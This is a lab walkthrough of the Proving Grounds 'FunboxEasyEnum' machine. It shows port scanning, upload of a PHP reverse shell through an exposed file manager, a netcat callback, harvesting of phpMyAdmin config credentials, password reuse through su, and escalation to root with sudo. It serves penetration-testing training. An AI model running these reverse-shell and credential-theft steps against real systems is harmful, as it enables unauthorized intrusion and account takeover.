---
layout: post
title: "Offsec Proving Grounds - Funboxenum Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-28
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, sudo, upload]
img: ":2025-11-28-funboxenum/Pasted-image-20251128152636.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# FunboxEasyEnum — Proving Grounds

**IP:** 192.168.152.132
**OS:** Ubuntu Linux
**Stack:** Apache 2.4.29 / phpMyAdmin 4.6.6 / Zerion Mini Shell 1.0 (mini.php)
**Vulnerability chain:** Zerion Mini Shell unauthenticated file upload → PHP reverse shell → `www-data` → `local.txt` at `/var/www/` → `/etc/phpmyadmin/config-db.php` credentials (`phpmyadmin:tgzbhnujm!`) → `su karla` (password reuse) → `sudo (ALL:ALL)` → root

---

## 1. Overview

FunboxEasyEnum is a beginner-friendly Linux box that chains a common web shell upload with a credential reuse escalation. Port 80 serves a default Apache page, but directory brute-force reveals two findings: `mini.php` — an exposed Zerion Mini Shell — and a `/phpmyadmin` install. Uploading a PHP reverse shell through `mini.php` lands a `www-data` foothold. From there, the local flag is found directly in `/var/www/`. The phpMyAdmin config file at `/etc/phpmyadmin/config-db.php` holds database credentials, and the password `tgzbhnujm!` is reused by the OS user `karla`. As `karla`, `sudo -l` shows unrestricted `(ALL:ALL)` access, completing the box.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.152.132
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.6p1 Ubuntu |
| 80 | HTTP | Apache httpd 2.4.29 (Ubuntu) |

### 2.2 Web Enumeration

Port 80 returns the Apache default page. I ran gobuster with PHP extension filtering:

```bash
gobuster dir -u http://192.168.152.132 \
  -w /usr/share/dirb/wordlists/big.txt \
  -x php -b 403,404
```

```
/javascript   (Status: 301)
/mini.php     (Status: 200)
/phpmyadmin   (Status: 301)
```

Browsing to `/mini.php` revealed **Zerion Mini Shell 1.0** — a file manager with unrestricted upload functionality. `/phpmyadmin` showed a login page, but attempting to log in as `root` with an empty password returned: *"Login without a password is forbidden by configuration (see AllowNoPassword)"*.

---

## 3. Vulnerability Identification

### Zerion Mini Shell — unauthenticated file upload to web root

`mini.php` accepts file uploads without authentication or extension filtering. Files land directly in `/var/www/html/` (Apache document root), making any uploaded PHP file immediately executable.

### phpMyAdmin config-db.php — hardcoded database credentials

Debian/Ubuntu phpMyAdmin installations store database credentials in `/etc/phpmyadmin/config-db.php`. This file is readable by the web server user `www-data`, and the password it contains is frequently reused by OS users.

---

## 4. Exploitation

### Step 1 — Upload PHP reverse shell via mini.php

```bash
cp /usr/share/webshells/php/php-reverse-shell.php monkey.php
# Edit $ip and $port
```

I browsed to `http://192.168.152.132/mini.php`, uploaded `monkey.php`, and triggered it:

```bash
nc -nlvp 80
curl http://192.168.152.132/monkey.php
```

```
connect to [192.168.45.245] from (UNKNOWN) [192.168.152.132] ...
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Why it works:** `mini.php` is a maintenance tool left exposed on a production server with no authentication and no file type checks. Any uploaded PHP file executes immediately under the Apache process user.

### Step 2 — Collect local.txt

```bash
ls /var/www/
# local.txt  html/
cat /var/www/local.txt
# 2dba890e42ad9547c50062055a04993e
```

---

## 5. Privilege Escalation

### Step 1 — Read phpMyAdmin config for credentials

```bash
cat /etc/phpmyadmin/config-db.php
```

```php
$dbuser='phpmyadmin';
$dbpass='tgzbhnujm!';
$basepath='';
$dbname='phpmyadmin';
$dbserver='localhost';
$dbport='3306';
$dbtype='mysql';
```

### Step 2 — Enumerate OS users and try password reuse

```bash
cat /etc/passwd
# users with /bin/bash: karla, harry, sally, goat, oracle, lissy
```

I tried `tgzbhnujm!` against each user via `su`:

```bash
su goat    # Authentication failure
su karla   # success
```

```
karla@funbox7:/etc/phpmyadmin$
```

### Step 3 — Sudo ALL → root

```bash
sudo -l
```

```
User karla may run the following commands on funbox7:
    (ALL : ALL) ALL
```

```bash
sudo cat /root/proof.txt
# 34c048a6cc00bcb25e7ec72912a055e1
```

**Why it works:** phpMyAdmin stores its database password in a plaintext config file readable by `www-data`. The server administrator reused that same password for their own OS account (`karla`). Once as `karla`, the unrestricted `sudo` rule means any command can be run as root — no exploit needed.

---

## 6. Proof

**local.txt:** `2dba890e42ad9547c50062055a04993e` (collected from `/var/www/local.txt` as `www-data` — see Step 2)

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
funbox7
root
34c048a6cc00bcb25e7ec72912a055e1

inet 192.168.152.132/24
```

---

## 7. What I Learned

**What worked:**

- Checking `/etc/phpmyadmin/config-db.php` after landing as `www-data` — this file is always present on Debian/Ubuntu phpMyAdmin installs and almost always readable by the web user
- Trying the config password against every user with a login shell before doing anything else — the cost is one `su` attempt per user
- Noting that `sudo (ALL:ALL) ALL` without NOPASSWD still works once you have the user's password from the previous step

**Key takeaway:**
Application config files under `/etc/` are a reliable credential source from a `www-data` shell. The pattern here — web app config → plaintext password → OS user reuse → unrestricted sudo — appears repeatedly on CTF/lab machines. The phpmyadmin config specifically is worth checking on any Ubuntu box that has phpMyAdmin installed.

---

## 8. References

- Zerion Mini Shell 1.0 — unauthenticated file upload
- `/etc/phpmyadmin/config-db.php` — plaintext credential storage (Debian/Ubuntu default install)
- Password reuse: application config → OS user → unrestricted sudo
